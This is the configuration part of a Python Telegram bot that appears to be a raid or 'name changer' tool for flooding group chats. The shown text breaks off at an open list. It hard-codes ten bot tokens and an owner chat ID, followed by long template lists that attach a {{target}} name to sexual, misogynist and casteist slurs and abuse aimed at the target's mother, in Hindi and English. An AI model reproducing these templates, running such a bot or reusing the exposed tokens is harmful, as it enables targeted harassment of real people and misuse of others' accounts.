# ═══════════════════════════════════════════════
#    𝗛 𝗢 𝗠 𝗜 𝗘 𝗦 ~ 𝟯.𝗢
#                                                                  𝗕𝘆  𝐃 𝐈 𝐏 𝐄 𝐒 𝐇 𝗗 𝗔 𝗗 𝗗 𝗬
# ═══════════════════════════════════════════════

import asyncio
import datetime
import html
import json
import logging
import math
import os
import sys
import time
from typing import Dict, List, Set

# Safe UTF-8 console output for Pydroid 3 / Termux / Windows
try:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    if hasattr(sys.stderr, "reconfigure"):
        sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

try:
    from telegram import Update
    from telegram.error import BadRequest, Forbidden, NetworkError, RetryAfter, TimedOut
    from telegram.ext import (
        Application,
        CommandHandler,
        ContextTypes,
        MessageHandler,
        filters,
    )
except ImportError:
    print('[DIPESH ERROR] Missing dependency. Run: pip install "python-telegram-bot==20.7"')
    sys.exit(1)

logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(message)s",
    level=logging.WARNING,
)
logging.getLogger("httpx").setLevel(logging.ERROR)
logging.getLogger("httpcore").setLevel(logging.ERROR)
logging.getLogger("telegram").setLevel(logging.ERROR)

# ═══════════════════════════════════════════════
#              CONFIG — TOKENS & OWNER
# ═══════════════════════════════════════════════

TOKENS: List[str] = [

    "9252442234:AAFxVzw5G5y1G8CzFLJHt-4JBCkPE4VQ8kA",

",9046513377:AAHOMb58tG1oa2ihqppC78FT-8VDTVqW9hc",

"9132688287:AAFq5Dbf7bZSwAhXpMQIt7-tX5n7qTfA3QU",

"9077881150:AAEoOYQrHpo721a8YpXarmr5kDxOHc2VrbI",

"9050772449:AAFuf2t9KV01m-HUOagv-xNCwpz12TxLSQ4",

"9159561650:AAEWhwOXTJifn7Ah5djwxRnBuip5C01DWQs",

"9146095595:AAHag1DCI0GoMRSVwgUsakPCcyacfO57he4",

"9160657159:AAEiNJu2oU1vXWTdoV6lX1OJadWBtvslM24",

"9287772372:AAGYLOu1_fZ4hFR1GOErLtkAW5KgLJDT2FQ",

"9162619397:AAHmXTuU4VnWEhoi4tF_BujnIabua4etH8Y",

]

OWNER_CHAT_ID = 8845586462 # chat id

BASE_DIR = (
    os.path.dirname(os.path.abspath(__file__))
    if "__file__" in globals()
    else os.getcwd()
)
SUDO_FILE = os.path.join(BASE_DIR, "sudo.json")
EXTRA_TOKENS_FILE = os.path.join(BASE_DIR, "extra_tokens.json")
MENU_PIC_FILE = os.path.join(BASE_DIR, "menu1_pic.jpg")
GAMEOVER_PIC_FILE = os.path.join(BASE_DIR, "gameover1_pic.jpg")
DEFAULT_PIC_FILE = os.path.join(BASE_DIR, "16262.png")

_LOCK_MSG = " ❌ अपनी मम्मी की शादी 𝑫𝒊𝒑𝒆𝒔𝒉 से करवा फिर 𝑺𝑼𝑫𝑶 मिलेगा रंडीके  😝💗 "

# ═══════════════════════════════════════════════
#              RUNTIME LIMITS & PACING
# ═══════════════════════════════════════════════
MAX_GCS = 100
START_TIME = time.time()

# ═══════════════════════════════════════════════
#              NAME CHANGER TEXTS
# ═══════════════════════════════════════════════
XREBEL_TEXTS = [
    "{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙💛𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🧡𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩵𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙💙𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩷𒈙🩷𒈙🩷𒈙💖𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🩶𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙🤎𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ƈӈƲƥ ʀƝɗƴƘǝ 𒈙💛𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
"{{target}}> ᗰᗩᖇᑕO ᗷᗩᗩᑭ Տᗴ ᑕᕼᑌᗪᗩI Kᕼᗩ 𒈙🩵𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩶𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷𒈙🩷 ",
]

XAKSHU_TEXTS = [
    " {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️🤙🏻🤙🏻✨️🤙🏻✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️😛✨️😛✨️😛✨️😛✨️😛✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️🥰✨️🥰",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️🪝",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️⚡",
" {{target}} > BₗₒₒDY ₘₒₜₕₑᵣ FᵤCₖₑᵣ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀🔥",
" {{target}} > Aᵏˢʰᵘ Pᵃᵖᵃ ˢᵉ Cʰᵘᵈ ✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀✨️👀",
]

XMARCO_TEXTS = [
    "{{target}} >> ᗰᗩᗪᗩᖇᑕᕼOᗪ 🤮ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🤍",
"{{target}} >> ᗰᗩᗪᗩᖇᑕᕼOᗪ 🤮ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙💚", "{{target}} >> ᗰᗩᗪᗩᖇᑕᕼOᗪ 🤮ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙💜", "{{target}} >> ᗰᗩᗪᗩᖇᑕᕼOᗪ 🤮𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🎀", "{{target}} >> ᗰᗩᗪᗩᖇᑕᕼOᗪ 🤮ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙🧡", "{{target}} >> ᗰᗩᗪᗩᖇᑕᕼOᗪ 🤮 ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡🩵", "{{target}} >> ᗰᗩᗪᗩᖇᑕᕼOᗪ 🤮 ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡𒈙ᥫ᭡💙",
]

XSID_TEXTS = [
    "〖🇦🇱〗 {{target}} ",
"〖🇦🇪〗 {{target}} ",
"〖🇧🇷〗 {{target}} ",
"〖🇦🇹〗 {{target}} ",
"〖🇧🇩〗 {{target}} ",
"〖🇦🇺〗 {{target}} ",
"〖🇮🇳〗 {{target}} ",
"〖🇮🇱〗 {{target}} ",
"〖🇯🇵〗 {{target}} ",
"〖🇬🇹〗 {{target}} ",
"〖🇮🇲〗 {{target}} ",
"〖🇰🇷 {{target}} ",
]

XNULL_TEXTS = [
    "◞❤️◟⸻ {{target}}  ⸻◞❤️◟", "◞🧡◟⸻ {{target}}  ⸻◞🧡◟",
    "◞💛◟⸻ {{target}}  ⸻◞💛◟", "◞💚◟⸻ {{target}}   ⸻◞💚◟",
    "◞🩵◟⸻ {{target}}  ⸻◞🩵◟", "◞💙◟⸻ {{target}}  ⸻◞💙◟",
    "◞💜◟⸻ {{target}}  ⸻◞💜◟", "◞🖤◟⸻ {{target}}   ⸻◞🖤◟",
    "◞🤍◟⸻ {{target}}  ⸻◞🤍◟", "◞🩷◟⸻ {{target}}  ⸻◞🩷◟",
    "◞❤️‍🩹◟⸻ {{target}}  ⸻◞❤️‍🩹◟", "◞💗◟⸻ {{target}}   ⸻◞💗◟",
    "◞💞◟⸻ {{target}}  ⸻◞💞◟", "◞💔◟⸻ {{target}}  ⸻◞💔◟",
    "◞❤️‍🔥◟⸻ {{target}}  ⸻◞❤️‍🔥◟", "◞🩶◟⸻ {{target}}   ⸻◞🩶◟",
"◞💖◟⸻ {{target}}  ⸻◞💖◟",
]

XARSH_TEXTS = [
    "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘑𝘢𝘱𝘢𝘯🇯🇵) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘉𝘢𝘯𝘨𝘭𝘢𝘥𝘦𝘴𝘩🇧🇩) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘈𝘧𝘨𝘢𝘯𝘪𝘴𝘵𝘢𝘯🇦🇫) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘉𝘩𝘶𝘵𝘢𝘯🇧🇹) ᴍ Cʜᴅᴜɴɢᴀ ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘊𝘩𝘪𝘯𝘢🇨🇳) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘐𝘯𝘥𝘪𝘢🇮🇳) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘈𝘳𝘨𝘦𝘯𝘵𝘪𝘯𝘢🇦🇷) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘊𝘢𝘯𝘢𝘥𝘢🇨🇦) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘐𝘴𝘳𝘢𝘦𝘭 🇮🇱) ᴍ Cʜᴅᴜɴɢᴀ",
"{{target}} Sᴀʏ Marco Pᴀᴘᴀ Sᴏʀʀʏ 🌸",
]

XDIPESH_TEXTS = [
    "{{target}} =  Fᴜᴄᴋ Yᴏᴜ <🫡>", "{{target}} =  Sʟᴀᴠᴇ <🤩>",
    "{{target}} =  Rᴀɴᴅɪ <🫠>", "{{target}} =  Gʜɪɴᴏɴɪ <😠>",
    "{{target}} =  Sᴀꜱᴛɪ Kᴜᴛɪʏᴀ <🥺>", "{{target}} =  Dʜᴀɴᴅᴇ Wᴀʟɪ <😉>",
    "{{target}} = Bɪᴛᴄʜ  <😀>", "{{target}} =  Lᴜɴᴅ Cʜᴜꜱ <😃>",
    "{{target}} =  MᴀᴅᴀʀCʜᴏᴅ <😆>", "{{target}} =  Kᴀʟᴡɪ <🤣>",
    "{{target}} =  Dʜᴀɴᴅᴇ Wᴀʟɪ <😅>", "{{target}} =  Mᴀᴀ Cʜᴜᴅᴀ <😋>",
]

XWAHAB_TEXTS = [
      "🦋⃟🌑", "🦋⃟🌒", "🦋⃟🌔", "🦋⃟🌕", "🦋⃟🌖",
    "🦋⃟🌗", "🦋⃟🌘", "🦋⃟🪐", "🦋⃟🌍", "🦋⃟🌎",
    "🦋⃟🌙", "🦋⃟☄️", "🦋⃟🌑", "🦋⃟🌒", "🦋⃟🌔",
    "🦋⃟🌕", "🦋⃟🌖", "🦋⃟🌗", "🦋⃟🌘", "🦋⃟🪐",
    "🦋⃟🌍", "🦋⃟🌎", "🦋⃟🌙", "🦋⃟☄️", "🦋⃟🫧",
]

XARCONS_TEXTS = [
        "〘🤍〙{ target } ¡! Tᴍʀ〘🤍〙",
    "〘🖤〙{ target } !¡ Tᴍʀ 〘🖤〙",
    "〘🤎〙{ target } !¡ Tᴍʀ 〘🤎〙",
    "〘💜〙{ target } ¡! Tᴍʀ 〘💜〙",
    "〘💙〙{ target } !¡ Tᴍʀ 〘💙〙",
    "〘🩵〙{ target } !¡ Tᴍʀ 〘🩵〙",
    "〘💚〙{ target } !¡ Tᴍʀ 〘💚〙",
    "〘💛〙{ target } !¡ Tᴍʀ 〘💛〙",
    "〘🧡〙{ target } !¡ Tᴍʀ 〘🧡〙",
    "〘❤️〙{ target } !¡ Tᴍʀ 〘❤️〙",
]

XAQIB_TEXTS = [
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌹",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🥀",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌺",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌷",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🪷",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌸",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//💮",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🏵️",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🪻",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌻",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌼",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🍂",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🍁",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//💐",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌹",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🪷",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//💮",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌷",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🪻",
    "亗 {{target}} 亗 🩷गुलाबी चूत वाला__//🌺",
]

XBHAVISHYA_TEXTS = [
      "Gᴜʟᴀᴍɪ ᴋʀ ——➤(🎀)",
    "Tᴇʀɪ Mᴀᴀ Cʜᴜᴅɪ ——➤(🎀)",
    "Sᴀʟᴀᴍ Tʜᴏᴋ ——➤(🎀)",
    "Cʜɪɴᴀᴀʀ ——➤(🎀)",
    "Mᴀᴢᴅᴏᴏʀ ——➤(🎀)",
    "Hᴀᴡᴀʙᴀᴢᴢ ——➤(🎀)",
    "Tᴍᴋʟ ——➤(🎀)",
    "ᴋᴀᴍᴢᴏʀ Kᴜᴛɪʏᴀ ——➤(🎀)",
    "Bʜᴇᴇᴋ Mᴀɴɢ ——➤(🎀)",
    "RɴᴅɪMᴏɴ ——➤(🎀)",
    "Cʜᴜᴅᴀɪ Kɪᴅᴅᴇ ——➤(🎀)",
    "Gʜᴀᴛɪʏᴀ Bᴇᴛᴀ ——➤(🎀)",
    "Tᴇʀᴀ Bᴀᴀᴘ xRᴇʙᴇʟ ——➤(🎀)",
    "GAɴᴅ Mᴀʀᴀ ᴍᴜʟʟᴇ ——➤(🎀)",
    "Cʜᴜᴅᴇɢɪ Tᴇʀɪ MA ——➤(🎀)",
    "BɪᴛCʜ ——➤(🎀)",
    "HɪᴊᴅᴜSᴏɴ ——➤(🎀)",
    "Nᴀʟɪ Sᴀғ Kᴀʀ ᴊAᴋᴇ ——➤(🎀)",
    "GʜɪNᴏɴɪ Rɴᴅ ——➤(🎀)",
    "Cʜᴏᴛɪ Jᴀᴀᴛ ——➤(🎀)",
    "TᴇRɪ Mᴀ Kalwɪ ——➤(🎀)",
    "Hɪᴊᴀʙ PᴇʜᴇN ——➤(🎀)",
    "Tᴍᴋᴄ Mᴀɪ Kᴏʏʟᴀ ——➤(🎀)",
]

XSHIV_TEXTS = [
    "चुदाई केन्द्र╰ʕ🥲ʔ╯", "चुदाई केन्द्र╰ʕ😈ʔ╯", "चुदाई केन्द्र╰ʕ😎ʔ╯", "चुदाई केन्द्र╰ʕ🗿ʔ╯", "चुदाई केन्द्र╰ʕ🥳ʔ╯", "चुदाई केन्द्र╰ʕ🫣ʔ╯", "चुदाई केन्द्र╰ʕ😹ʔ╯", "चुदाई केन्द्र╰ʕ🤢ʔ╯", "चुदाई केन्द्र╰ʕ🤮ʔ╯", "चुदाई केन्द्र╰ʕ🤬ʔ╯", "चुदाई केन्द्र╰ʕ🥵ʔ╯", "चुदाई केन्द्र╰ʕ😖ʔ╯", "चुदाई केन्द्र╰ʕ😵‍💫ʔ╯", "चुदाई केन्द्र╰ʕ😫ʔ╯", "चुदाई केन्द्र╰ʕ😖ʔ╯", "चुदाई केन्द्र╰ʕ😅ʔ╯", "चुदाई केन्द्र╰ʕ😚ʔ╯", "चुदाई केन्द्र╰ʕ😙ʔ╯", "चुदाई केन्द्र╰ʕ😗ʔ╯", "चुदाई केन्द्र╰ʕ🫠ʔ╯", "चुदाई केन्द्र╰ʕ🙂‍↕️ʔ╯", "चुदाई केन्द्र╰ʕ🙂‍↔️ʔ╯", "चुदाई केन्द्र╰ʕ🫤ʔ╯", "चुदाई केन्द्र╰ʕ😕ʔ╯", "चुदाई केन्द्र╰ʕ😂ʔ╯", "चुदाई केन्द्र╰ʕ🤣ʔ╯", "चुदाई केन्द्र╰ʕ😭ʔ╯", "चुदाई केन्द्र╰ʕ😱ʔ╯", "चुदाई केन्द्र╰ʕ🫩ʔ╯", "चुदाई केन्द्र╰ʕ👿ʔ╯", "चुदाई केन्द्र╰ʕ🥶ʔ╯", "चुदाई केन्द्र╰ʕ😮‍💨ʔ╯", "चुदाई केन्द्र╰ʕ😒ʔ╯", "चुदाई केन्द्र╰ʕ😠ʔ╯", "चुदाई केन्द्र╰ʕ😡ʔ╯", "चुदाई केन्द्र╰ʕ😓ʔ╯", "चुदाई केन्द्र╰ʕ😲ʔ╯", "चुदाई केन्द्र╰ʕ😮ʔ╯", "चुदाई केन्द्र╰ʕ😻ʔ╯",
]

XKENTO_TEXTS = [
    "✩‧₊˚😂˖ ᡣ𐭩 ⊹", "✩‧₊˚😭˖ ᡣ𐭩 ⊹", "✩‧₊˚🤣˖ ᡣ𐭩 ⊹", "✩‧₊˚🤪˖ ᡣ𐭩 ⊹", "✩‧₊˚🤗˖ ᡣ𐭩 ⊹", "✩‧₊˚🤬˖ ᡣ𐭩 ⊹", "✩‧₊˚😤˖ ᡣ𐭩 ⊹", "✩‧₊˚😒˖ ᡣ𐭩 ⊹", "✩‧₊˚🙄˖ ᡣ𐭩 ⊹", "✩‧₊˚😰˖ ᡣ𐭩 ⊹",
"✩‧₊˚😓˖ ᡣ𐭩 ⊹", "✩‧₊˚😲˖ ᡣ𐭩 ⊹", "✩‧₊˚🤮˖ ᡣ𐭩 ⊹", "✩‧₊˚😵˖ ᡣ𐭩 ⊹", "✩‧₊˚🤧˖ ᡣ𐭩 ⊹", "✩‧₊˚😇˖ ᡣ𐭩 ⊹", "✩‧₊˚🤢˖ ᡣ𐭩 ⊹", "✩‧₊˚🤮˖ ᡣ𐭩 ⊹", "✩‧₊˚😈˖ ᡣ𐭩 ⊹", "✩‧₊˚👻˖ ᡣ𐭩 ⊹",
"✩‧₊˚😖˖ ᡣ𐭩 ⊹", "✩‧₊˚😣˖ ᡣ𐭩 ⊹", "✩‧₊˚😎˖ ᡣ𐭩 ⊹", "✩‧₊˚😹˖ ᡣ𐭩 ⊹", "✩‧₊˚😻˖ ᡣ𐭩 ⊹", "✩‧₊˚🙈˖ ᡣ𐭩 ⊹", "✩‧₊˚🙉˖ ᡣ𐭩 ⊹", "✩‧₊˚🙊˖ ᡣ𐭩 ⊹", "✩‧₊˚❤️˖ ᡣ𐭩 ⊹", "✩‧₊˚💘˖ ᡣ𐭩 ⊹",
"✩‧₊˚💞˖ ᡣ𐭩 ⊹", "✩‧₊˚💕˖ ᡣ𐭩 ⊹", "✩‧₊˚💖˖ ᡣ𐭩 ⊹", "✩‧₊˚🖤 ᡣ𐭩 ⊹", "✩‧₊˚🩶˖ ᡣ𐭩 ⊹", "✩‧₊˚😂˖ ᡣ𐭩 ⊹", "✩‧₊˚❤️‍🔥˖ ᡣ𐭩 ⊹", "✩‧₊˚❤️‍🩹˖ ᡣ𐭩 ⊹", "✩‧₊˚🩵˖ ᡣ𐭩 ⊹", "✩‧₊˚🩷˖ ᡣ𐭩 ⊹", "✩‧₊˚🔥˖ ᡣ𐭩 ⊹", "✩‧₊˚🎀˖ ᡣ𐭩 ⊹", "✩‧₊˚🥤˖ ᡣ𐭩 ⊹", "✩‧₊˚💀˖ ᡣ𐭩 ⊹", "✩‧₊˚💢˖ ᡣ𐭩 ⊹", "✩‧₊˚🌙˖ ᡣ𐭩 ⊹", "✩‧₊˚💔˖ ᡣ𐭩 ⊹", "✩‧₊˚🕊️˖ ᡣ𐭩 ⊹", "✩‧₊˚💫˖ ᡣ𐭩 ⊹", "✩‧₊˚💗˖ ᡣ𐭩 ⊹",
"✩‧₊˚💋˖ ᡣ𐭩 ⊹", "✩‧₊˚💦˖ ᡣ𐭩 ⊹", "✩‧₊˚🙆🏻‍♀️˖ ᡣ𐭩 ⊹", "✩‧₊˚🤦🏻‍♀️˖ ᡣ𐭩 ⊹", "✩‧₊˚🧚🏻‍♀️˖ ᡣ𐭩 ⊹", "✩‧₊˚💐˖ ᡣ𐭩 ⊹", "✩‧₊˚🌹˖ ᡣ𐭩 ⊹", "✩‧₊˚🥀˖ ᡣ𐭩 ⊹", "✩‧₊˚🌺˖ ᡣ𐭩 ⊹", "✩‧₊˚🌷˖ ᡣ𐭩 ⊹",
"✩‧₊˚🌸˖ ᡣ𐭩 ⊹", "✩‧₊˚💮˖ ᡣ𐭩 ⊹", "✩‧₊˚🏵️˖ ᡣ𐭩 ⊹", "✩‧₊˚🌻˖ ᡣ𐭩 ⊹", "✩‧₊˚🌼˖ ᡣ𐭩 ⊹", "✩‧₊˚🍂˖ ᡣ𐭩 ⊹", "✩‧₊˚🍃˖ ᡣ𐭩 ⊹", "✩‧₊˚🌊˖ ᡣ𐭩 ⊹", "✩‧₊˚❄️˖ ᡣ𐭩 ⊹", "✩‧₊˚🌀˖ ᡣ𐭩 ⊹",
"✩‧₊˚🌪️˖ ᡣ𐭩 ⊹", "✩‧₊˚🐕˖ ᡣ𐭩 ⊹", "✩‧₊˚🍫˖ ᡣ𐭩 ⊹", "✩‧₊˚🥂 ᡣ𐭩 ⊹", "✩‧₊˚🍷˖ ᡣ𐭩 ⊹", "✩‧₊˚👾˖ ᡣ𐭩 ⊹", "✩‧₊˚🎭˖ ᡣ𐭩 ⊹", "✩‧₊˚⚙️ ᡣ𐭩 ⊹", "✩‧₊˚⚰️˖ ᡣ𐭩 ⊹", "✩‧₊˚♥️˖ ᡣ𐭩 ⊹",

]

XRISHU_TEXTS = [
